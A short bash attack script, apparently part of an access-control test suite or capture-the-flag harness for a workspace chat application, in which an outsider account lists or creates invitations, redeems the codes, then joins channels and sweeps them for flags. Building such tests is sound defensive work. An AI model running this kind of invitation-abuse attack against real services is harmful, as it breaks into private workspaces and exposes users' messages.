#!/usr/bin/env bash
# Attack: get into a workspace through its invitations.
#
# Invitations are the only way into an invite-only workspace, and only admins
# and owners may list or create them. The outsider (a) lists each workspace's
# invitations and redeems any code it is shown, and (b) tries to create an
# invitation for itself and redeem that. If either works it is now a member,
# so it joins the channels and reads them.
set -uo pipefail
cd "$(dirname "$0")"; . ./_lib.sh
t=$(outsider); me=$(my_id "$t")
codes(){ python3 -c '
import sys, json
def walk(o):
    if isinstance(o, dict):
        if isinstance(o.get("code"), str): print(o["code"])
        for v in o.values(): walk(v)
    elif isinstance(o, list):
        for x in o: walk(x)
for line in sys.stdin:
    try: walk(json.loads(line))
    except Exception: pass'; }
for s in $(workspace_slugs "$t"); do
  { api "$t" GET "/api/workspaces/$s/invitations"
    api "$t" POST "/api/workspaces/$s/invitations" '{"max_uses":5}'
    api "$t" POST "/api/workspaces/$s/invitations" "{\"invited_user_id\":$(jid "$me")}"
  } | codes | while read -r code; do api "$t" POST "/api/invitations/$code/accept" >/dev/null; done
done
forget                                         # look again, now possibly as a member
{ for s in $(workspace_slugs "$t"); do api "$t" GET "/api/workspaces/$s?include_archived=1"; api "$t" GET "/api/workspaces/$s/groups"; done
  for c in $(channel_ids "$t"); do api "$t" POST "/api/channels/$c/join" >/dev/null; done
  sweep_all "$t"
} | flags
